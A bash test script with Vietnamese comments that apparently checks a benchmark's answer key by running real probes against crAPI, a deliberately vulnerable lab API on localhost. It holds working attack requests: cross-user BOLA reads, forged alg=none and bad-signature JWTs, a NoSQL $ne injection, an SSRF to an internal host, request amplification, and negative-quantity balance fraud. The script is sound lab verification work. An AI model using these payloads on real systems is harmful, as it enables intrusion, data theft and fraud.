#!/usr/bin/env bash
# Dò hành vi thật cho từng dòng đáp án của crAPI. Thêm 04/10/2026.
#
# ===========================================================================================
# VÌ SAO FILE NÀY TỒN TẠI
#
# Trước hôm nay đáp án crAPI có 16 dòng với `basis` như sau: **9 dòng `doc`, 5 dòng `source`, 1
# dòng `inferred`, và đúng 1 dòng `measured`**. Đếm bằng:
#
#     python -c "import json,collections; print(collections.Counter(
#       x['basis'] for x in json.load(open('targets/crapi/ground_truth.json'))['entries']))"
#
# Tức mẫu số của app lớn nhất trong ba app gần như toàn bộ là **lời khai của người khác**, chép
# từ danh sách thử thách upstream. expensr thì ngược lại, mọi dòng đều đo được và chạy lại được
# bằng `targets/expensr/probe_vulns.sh`. Chênh lệch đó không phải chuyện phong cách: đề cương mục
# 5.2 lấy đáp án làm mẫu số của **tỷ lệ phát hiện đúng**, nên một dòng đáp án sai làm con số đó
# sai mà không có gì báo, và `docs/SOAT_DAP_AN.md` mục "Chỗ nặng nhất về phương pháp" đã nói đúng
# chuyện này.
#
# Và nó **không** phải lo xa. Lượt dò hôm nay tìm ra một dòng mà bản ghi cũ mô tả **thiếu điều
# kiện**, xem `crapi-06` ở dưới: sự khuếch đại chỉ xảy ra khi `repeat_request_if_failed=true`
# **và** đích trả non-200. Một lượt dò đặt cờ đó là `false`, như lần đầu tôi làm, sẽ đo ra "không
# tái hiện" và kết luận ngược hẳn.
#
# ===========================================================================================
# KHÁC `targets/expensr/probe_vulns.sh` Ở MỘT CHỖ, VÀ CHỖ ĐÓ QUYẾT CÁCH VIẾT CẢ FILE
#
# expensr có **bản đã vá**, nên mỗi phép dò ở đó là một phép so hai chiều: bản có lỗ hổng phải lộ,
# bản đã vá phải chặn. crAPI **không có bản đã vá**, người học đã chốt là không vá, xem
# `docs/PLAN.md` ô làn B tuần 5. Nên ở đây không có chiều thứ hai, và một phép dò chỉ kiểm "lộ"
# thì nó qua được cả khi endpoint trả 200 cho **mọi** thứ.
#
# Thay chiều thứ hai bằng **đối chứng trong cùng một lượt**: mỗi dòng đi kèm ít nhất một request
# mà kết quả phải **khác**. Ví dụ `crapi-01` không chỉ hỏi "adam đọc được xe của pogba chưa", nó
# còn hỏi "một uuid không tồn tại có trả 404 không". Không có vế sau thì 200 có thể chỉ nghĩa là
# endpoint luôn trả 200. Đây đúng câu
# `vendor/strix/strix/skills/analysis/fix_verification.md:81`: "a test that passes both with and
# without the patch is proving nothing", áp cho một app không có bản vá để so.
#
# ===========================================================================================
# KỊCH BẢN NÀY LÀM BẨN DỮ LIỆU, CỐ Ý
#
# Nó đặt một đơn hàng số lượng âm, áp một mã giảm giá, sửa một đơn đã giao, và đổi tên một video.
# Sau khi chạy phải dựng lại:
#
#     ./scripts/dung_lai_moi_truong.sh crapi
#
# Khác expensr ở chỗ dựng lại crAPI mất **vài phút** chứ vài giây, nên đừng chạy kịch bản này
# trong một vòng lặp.
#
# Dùng:
#     ./targets/crapi/probe_vulns.sh
# ===========================================================================================
set -u

BASE="${BASE:-http://localhost:8888}"
# Host nội bộ mà `contact_mechanic` gọi ra được. **Không phải `localhost:8000`** như `example` của
# đặc tả khai: đó là localhost của chính container workshop, và lượt dò đầu tiên của tôi tin nó
# rồi đo ra "không kết nối được" cho cả `crapi-06` lẫn `crapi-11`.
NOI_BO="${NOI_BO:-http://crapi-web}"

so_qua=0
so_truot=0

PY="${PY:-python3}"

login() {
  curl -s -m 20 -X POST "$BASE/identity/api/auth/login" -H 'Content-Type: application/json' \
    -d "{\"email\":\"$1\",\"password\":\"$2\"}" |
    "$PY" -c 'import json,sys; print(json.load(sys.stdin).get("token",""))'
}

# ma <token> <method> <path> [body] -> mã trạng thái
ma() {
  local tok="$1" method="$2" path="$3" body="${4:-}"
  local args=(-s -o /dev/null -w '%{http_code}' -m 30 -X "$method" "$BASE$path")
  [ -n "$tok" ] && args+=(-H "Authorization: Bearer $tok")
  [ -n "$body" ] && args+=(-H 'Content-Type: application/json' -d "$body")
  curl "${args[@]}"
}

# than <token> <method> <path> [body] -> thân câu trả lời, một dòng
than() {
  local tok="$1" method="$2" path="$3" body="${4:-}"
  local args=(-s -m 60 -X "$method" "$BASE$path")
  [ -n "$tok" ] && args+=(-H "Authorization: Bearer $tok")
  [ -n "$body" ] && args+=(-H 'Content-Type: application/json' -d "$body")
  curl "${args[@]}" | tr -d '\n'
}

# co_chuoi <chuỗi> <văn bản> -> `co` hoặc `khong`
co_chuoi() {
  case "$2" in *"$1"*) echo co ;; *) echo khong ;; esac
}

# kiem <dòng đáp án> <nhãn> <mong> <đo được> [ghi chú]
kiem() {
  local dong="$1" nhan="$2" mong="$3" thuc="$4" ghi="${5:-}"
  if [ "$thuc" = "$mong" ]; then
    so_qua=$((so_qua + 1))
    printf 'QUA    %-11s %-46s %s\n' "$dong" "$nhan" "$thuc"
  else
    so_truot=$((so_truot + 1))
    printf 'TRUOT  %-11s %-46s do %s, mong %s   %s\n' "$dong" "$nhan" "$thuc" "$mong" "$ghi"
  fi
}

A="$(login adam007@example.com 'adam007!123')"
P="$(login pogba006@example.com 'pogba006!123')"
if [ -z "$A" ] || [ -z "$P" ]; then
  echo "FATAL: không đăng nhập được adam và pogba. crAPI đã seed xong chưa?" >&2
  exit 2
fi

# uuid xe của pogba, đọc động chứ ghi cứng: crAPI sinh uuid mới mỗi lần `down -v`.
XE_POGBA="$(than "$P" GET /identity/api/v2/vehicle/vehicles |
  "$PY" -c 'import json,sys; d=json.load(sys.stdin); print(d[0]["uuid"] if d else "")')"
if [ -z "$XE_POGBA" ]; then
  echo "FATAL: pogba không có xe nào, seed chưa xong" >&2
  exit 2
fi

# ===========================================================================================
# crapi-01, BOLA: đọc vị trí xe của người khác
# ===========================================================================================
b="$(than "$A" GET "/identity/api/v2/vehicle/$XE_POGBA/location")"
kiem 'crapi-01' 'adam doc duoc vi tri xe cua pogba' 200 \
  "$(ma "$A" GET "/identity/api/v2/vehicle/$XE_POGBA/location")"
# Thân trả kèm email chủ xe, nên nó không chỉ là một toạ độ.
kiem 'crapi-01' 'than tra kem email cua chu xe' co "$(co_chuoi 'pogba006@example.com' "$b")"
# Đối chứng: uuid không tồn tại phải 404. Thiếu vế này thì 200 ở trên có thể chỉ nghĩa là
# endpoint trả 200 cho mọi uuid.
kiem 'crapi-01' 'doi chung: uuid khong ton tai -> 404' 404 \
  "$(ma "$A" GET /identity/api/v2/vehicle/00000000-0000-0000-0000-000000000000/location)"

# ===========================================================================================
# crapi-02, BOLA: đọc báo cáo thợ máy của người khác
# ===========================================================================================
b="$(than "$A" GET '/workshop/api/mechanic/mechanic_report?report_id=1')"
kiem 'crapi-02' 'adam doc duoc report_id=1' 200 \
  "$(ma "$A" GET '/workshop/api/mechanic/mechanic_report?report_id=1')"
# Chủ xe của report 1 **không phải** adam. Đó mới là chỗ lỗ hổng nằm, chứ không phải chuyện
# endpoint trả 200.
#
# Đọc chủ xe ra rồi so với adam, chứ **không** ghim cứng một email cụ thể. Bản đầu ghim
# `robot001@example.com` vì lượt dò tay hôm đó thấy vậy, rồi một lượt `down -v` seed lại và
# report 1 sang chủ khác, phép kiểm TRUOT trong khi lỗ hổng không đổi gì. Một phép kiểm phụ
# thuộc thứ tự seed là một phép kiểm sẽ báo nhầm.
chu_xe="$(echo "$b" | "$PY" -c 'import json,sys
try: print(json.load(sys.stdin)["vehicle"]["owner"]["email"])
except Exception: print("?")')"
kiem 'crapi-02' 'chu xe cua report 1 khong phai adam' co \
  "$(if [ "$chu_xe" != "adam007@example.com" ] && [ "$chu_xe" != "?" ]; then echo co; else echo khong; fi)" \
  "chu xe doc duoc: $chu_xe"
kiem 'crapi-02' 'doi chung: report_id=99999 -> khong 200' khong \
  "$(if [ "$(ma "$A" GET '/workshop/api/mechanic/mechanic_report?report_id=99999')" = "200" ]; \
     then echo co; else echo khong; fi)"

# ===========================================================================================
# crapi-04, BOPLA: danh sách bài viết trả kèm email và vehicleid
# ===========================================================================================
b="$(than "$A" GET /community/api/v2/community/posts/recent)"
kiem 'crapi-04' 'bai viet gan day tra kem email tac gia' co "$(co_chuoi '"email"' "$b")"
kiem 'crapi-04' 'va tra kem vehicleid tac gia' co "$(co_chuoi '"vehicleid"' "$b")"
# Đối chứng: đó là email của **người khác**, không phải của chính người gọi.
kiem 'crapi-04' 'email lo ra la cua nguoi khac' co "$(co_chuoi 'robot001@example.com' "$b")"

# ===========================================================================================
# crapi-05, BOPLA: video profile trả kèm thuộc tính nội bộ
# ===========================================================================================
b="$(than "$A" GET /identity/api/v2/user/videos/1)"
kiem 'crapi-05' 'video tra kem conversion_params' co "$(co_chuoi 'conversion_params' "$b")"

# ===========================================================================================
# crapi-10, BOPLA: ghi được thuộc tính nội bộ đó
# ===========================================================================================
than "$A" PUT /identity/api/v2/user/videos/1 \
  '{"videoName":"do-crapi-10","conversion_params":"-v codec gif"}' > /dev/null
b="$(than "$A" GET /identity/api/v2/user/videos/1)"
kiem 'crapi-10' 'conversion_params ghi de duoc' co "$(co_chuoi 'codec gif' "$b")"

# ===========================================================================================
# crapi-16, BFLA: endpoint quản trị trả dữ liệu mọi người dùng cho danh tính thường
# ===========================================================================================
b="$(than "$A" GET /workshop/api/management/users/all)"
kiem 'crapi-16' 'danh tinh thuong goi duoc endpoint quan tri' 200 \
  "$(ma "$A" GET /workshop/api/management/users/all)"
kiem 'crapi-16' 'tra email cua nguoi dung khac' co "$(co_chuoi 'pogba006@example.com' "$b")"
kiem 'crapi-16' 'tra ca so du' co "$(co_chuoi 'available_credit' "$b")"

# ===========================================================================================
# crapi-15, BROKEN_AUTH: dashboard không kiểm chữ ký
#
# Bản ghi cũ mang `basis: inferred`, tức nó là suy luận từ mã nguồn. Lượt này đo được, và nó
# **nặng hơn** bản ghi cũ: không chỉ `alg=none` lọt, một token thật bị **sửa hỏng chữ ký** cũng
# lọt. Nên đây là bỏ qua xác thực hoàn toàn chứ một lỗi chọn thuật toán.
# ===========================================================================================
TOKEN_NONE="$("$PY" - <<'PYJWT'
import base64, json, time
b = lambda x: base64.urlsafe_b64encode(x).rstrip(b"=").decode()
now = int(time.time())
h = b(json.dumps({"alg": "none", "typ": "JWT"}, separators=(",", ":")).encode())
p = b(json.dumps({"sub": "admin@example.com", "role": "ROLE_ADMIN",
                  "iat": now, "exp": now + 900}, separators=(",", ":")).encode())
print(f"{h}.{p}.")
PYJWT
)"
b="$(than "$TOKEN_NONE" GET /identity/api/v2/user/dashboard)"
kiem 'crapi-15' 'token alg=none duoc nhan' 200 \
  "$(ma "$TOKEN_NONE" GET /identity/api/v2/user/dashboard)"
kiem 'crapi-15' 'va no tra dashboard cua admin' co "$(co_chuoi 'admin@example.com' "$b")"
kiem 'crapi-15' 'token that bi sua hong chu ky cung lot' 200 \
  "$(ma "${A%.*}.AAAAinvalid" GET /identity/api/v2/user/dashboard)"
# Đối chứng: không có token thì **không** vào được. Thiếu vế này thì ba phép trên có thể chỉ
# nghĩa là endpoint công khai. crAPI trả 404 chứ 401 ở đây, nên phép kiểm hỏi "khác 200".
kiem 'crapi-15' 'doi chung: khong token -> khong 200' khong \
  "$(if [ "$(ma '' GET /identity/api/v2/user/dashboard)" = "200" ]; then echo co; else echo khong; fi)"

# ===========================================================================================
# crapi-12, INJECTION: NoSQL ở validate-coupon
# ===========================================================================================
b="$(than "$A" POST /community/api/v2/coupon/validate-coupon '{"coupon_code":{"$ne":"x"}}')"
kiem 'crapi-12' 'toan tu $ne tra ve mot coupon that' co "$(co_chuoi 'coupon_code' "$b")"
# Đối chứng: một mã **không tồn tại** viết đúng kiểu chuỗi phải không trả gì. Đây là vế chứng
# minh `$ne` thật sự đi vào truy vấn chứ endpoint trả bừa.
b2="$(than "$A" POST /community/api/v2/coupon/validate-coupon '{"coupon_code":"KHONGTONTAI999"}')"
kiem 'crapi-12' 'doi chung: ma chuoi khong ton tai -> rong' khong "$(co_chuoi 'coupon_code' "$b2")"

# ===========================================================================================
# crapi-14, BROKEN_AUTH: tạo báo cáo dịch vụ không cần token
# ===========================================================================================
VIN_ADAM="$(than "$A" GET /identity/api/v2/vehicle/vehicles |
  "$PY" -c 'import json,sys; d=json.load(sys.stdin); print(d[0]["vin"] if d else "")')"
q="mechanic_code=TRAC_JHN&problem_details=do-crapi-14&vin=$VIN_ADAM"
kiem 'crapi-14' 'tao report khong can token' 200 \
  "$(ma '' GET "/workshop/api/mechanic/receive_report?$q")"
kiem 'crapi-14' 'va no tra ve report_link' co \
  "$(co_chuoi 'report_link' "$(than '' GET "/workshop/api/mechanic/receive_report?$q")")"

# ===========================================================================================
# crapi-11, SSRF: máy chủ gọi ra URL do client đặt
#
# Phép chứng minh: trỏ `mechanic_api` sang một host nội bộ **không liên quan gì** tới API thợ
# máy, rồi xem thân câu trả lời của host đó có bị trả ngược về client không. Đây là SSRF đọc
# được, nặng hơn SSRF mù.
# ===========================================================================================
b="$(than "$A" POST /workshop/api/merchant/contact_mechanic \
  "{\"mechanic_api\":\"http://mailhog:8025/api/v2/messages\",\"mechanic_code\":\"TRAC_JHN\",\"number_of_repeats\":1,\"repeat_request_if_failed\":false,\"problem_details\":\"do-crapi-11\",\"vin\":\"$VIN_ADAM\"}")"
kiem 'crapi-11' 'may chu lay URL noi bo do client dat' co \
  "$(co_chuoi 'response_from_mechanic_api' "$b")"
# Đối chứng: host không phân giải được phải báo lỗi. Không có vế này thì phép trên có thể chỉ
# nghĩa là endpoint luôn trả một khoá tên như vậy.
b2="$(than "$A" POST /workshop/api/merchant/contact_mechanic \
  "{\"mechanic_api\":\"http://khong-ton-tai-abc123:9/\",\"mechanic_code\":\"TRAC_JHN\",\"number_of_repeats\":1,\"repeat_request_if_failed\":false,\"problem_details\":\"doi-chung\",\"vin\":\"$VIN_ADAM\"}")"
kiem 'crapi-11' 'doi chung: host khong ton tai -> bao loi' co \
  "$(co_chuoi 'Could not connect' "$b2")"

# ===========================================================================================
# crapi-06, RESOURCE_CONSUMPTION: khuếch đại tải
#
# **Bản ghi đáp án cũ thiếu điều kiện, và chỗ này là kết quả đáng nhất của cả lượt dò.** Đọc
# `targets/crapi-src/services/workshop/crapi/merchant/views.py:82-115`: vòng lặp `break` ngay khi
# đích trả 200, và nó chỉ lặp tiếp khi `repeat_request_if_failed` là **true**. Nên:
#
#   repeat_request_if_failed=false  -> đúng 1 request ra ngoài, bất kể number_of_repeats
#   repeat_request_if_failed=true + đích trả non-200 -> number_of_repeats+1 request
#
# Lượt dò đầu của tôi đặt cờ đó là `false` và đo ra "không tái hiện", tức **kết luận ngược hẳn**
# so với sự thật. Ghi lại vì một lượt dò khác cũng sẽ mắc đúng vậy: `example` của đặc tả khai
# `repeat_request_if_failed: false`.
#
# Đo bằng **thời gian**, vì số request ra ngoài không đếm được từ phía client. Đo được
# 04/10/2026 trên máy của nhóm: 1 lượt 0,52 giây, 10 lượt 1,91 giây, 50 lượt 8,80 giây, tức
# xấp xỉ tuyến tính 0,17 giây mỗi lượt. Ngưỡng dưới đây đặt **lỏng** (gấp 3) chứ gấp 10, vì một
# phép kiểm theo thời gian chạy trên máy khác sẽ cho con số khác và một phép kiểm hay báo nhầm
# là một phép kiểm sẽ bị tắt.
# ===========================================================================================
do_lap() {
  curl -s -m 300 -o /dev/null -w '%{time_total}' -X POST \
    "$BASE/workshop/api/merchant/contact_mechanic" \
    -H "Authorization: Bearer $A" -H 'Content-Type: application/json' \
    -d "{\"mechanic_api\":\"$NOI_BO/workshop/api/mechanic/mechanic_report?report_id=99999\",\"mechanic_code\":\"TRAC_JHN\",\"number_of_repeats\":$1,\"repeat_request_if_failed\":true,\"problem_details\":\"do-crapi-06\",\"vin\":\"$VIN_ADAM\"}"
}
t1="$(do_lap 1)"
t50="$(do_lap 50)"
kiem 'crapi-06' '50 lap ton it nhat gap 3 lan 1 lap' co \
  "$("$PY" -c "print('co' if $t50 > 3 * $t1 else 'khong')")" \
  "1 lap $t1 giay, 50 lap $t50 giay"
# Đối chứng: cùng `number_of_repeats` nhưng cờ `false` thì **không** khuếch đại. Đây là vế
# chứng minh biến điều khiển đúng là cặp (cờ, số lần) chứ một mình số lần.
t50f="$(curl -s -m 300 -o /dev/null -w '%{time_total}' -X POST \
  "$BASE/workshop/api/merchant/contact_mechanic" \
  -H "Authorization: Bearer $A" -H 'Content-Type: application/json' \
  -d "{\"mechanic_api\":\"$NOI_BO/workshop/api/mechanic/mechanic_report?report_id=99999\",\"mechanic_code\":\"TRAC_JHN\",\"number_of_repeats\":50,\"repeat_request_if_failed\":false,\"problem_details\":\"doi-chung\",\"vin\":\"$VIN_ADAM\"}")"
kiem 'crapi-06' 'doi chung: co false thi 50 lap khong khuech dai' co \
  "$("$PY" -c "print('co' if $t50f < 3 * $t1 else 'khong')")" \
  "1 lap $t1 giay, 50 lap co false $t50f giay"

# ===========================================================================================
# crapi-08, BOPLA: số lượng âm làm tăng số dư
#
# Một trong bốn dòng mà `docs/SOAT_DAP_AN.md` xếp là "cần quyết". Lượt này đo được dứt khoát.
# ===========================================================================================
so_du() {
  than "$A" GET /identity/api/v2/user/dashboard |
    "$PY" -c 'import json,sys; print(json.load(sys.stdin)["available_credit"])'
}
truoc="$(so_du)"
b="$(than "$A" POST /workshop/api/shop/orders '{"product_id":1,"quantity":-10}')"
sau="$(so_du)"
kiem 'crapi-08' 'dat hang so luong am duoc nhan' co "$(co_chuoi 'successfully' "$b")"
kiem 'crapi-08' 'so du TANG sau khi mua' co \
  "$("$PY" -c "print('co' if $sau > $truoc else 'khong')")" "truoc $truoc, sau $sau"
# Đối chứng: một đơn số lượng dương phải **giảm** số dư. Thiếu vế này thì phép trên qua được cả
# khi endpoint cộng tiền cho mọi đơn.
truoc2="$sau"
than "$A" POST /workshop/api/shop/orders '{"product_id":1,"quantity":1}' > /dev/null
sau2="$(so_du)"
kiem 'crapi-08' 'doi chung: so luong duong thi GIAM so du' co \
  "$("$PY" -c "print('co' if $sau2 < $truoc2 else 'khong')")" "truoc $truoc2, sau $sau2"

# ===========================================================================================
# crapi-17, BOPLA: sửa số lượng của đơn đã giao
#
# Dòng thứ hai trong bốn dòng "cần quyết". Đo được nửa nặng của nó: **ghi đè được** `quantity`
# của một đơn đã ở trạng thái cuối. Nửa còn lại của mô tả gốc, "rồi trả hàng để được hoàn nhiều
# hơn", **chưa dò**, nên đừng đọc phép này như đã chứng minh cả câu.
# ===========================================================================================
don="$(than "$A" POST /workshop/api/shop/orders '{"product_id":1,"quantity":1}' |
  "$PY" -c 'import json,sys; print(json.load(sys.stdin).get("id",""))')"
if [ -n "$don" ]; then
  than "$A" PUT "/workshop/api/shop/orders/$don" '{"quantity":99,"status":"delivered"}' > /dev/null
  b="$(than "$A" GET "/workshop/api/shop/orders/$don")"
  kiem 'crapi-17' 'sua duoc quantity cua don da giao' co "$(co_chuoi '"quantity":99' "$b")"
else
  so_truot=$((so_truot + 1))
  printf 'TRUOT  %-11s %-46s khong tao duoc don\n' 'crapi-17' 'tien de'
fi

echo
echo "qua $so_qua, truot $so_truot"
echo
echo "DU LIEU DA BAN. Dung lai bang: ./scripts/dung_lai_moi_truong.sh crapi"
[ "$so_truot" -eq 0 ]
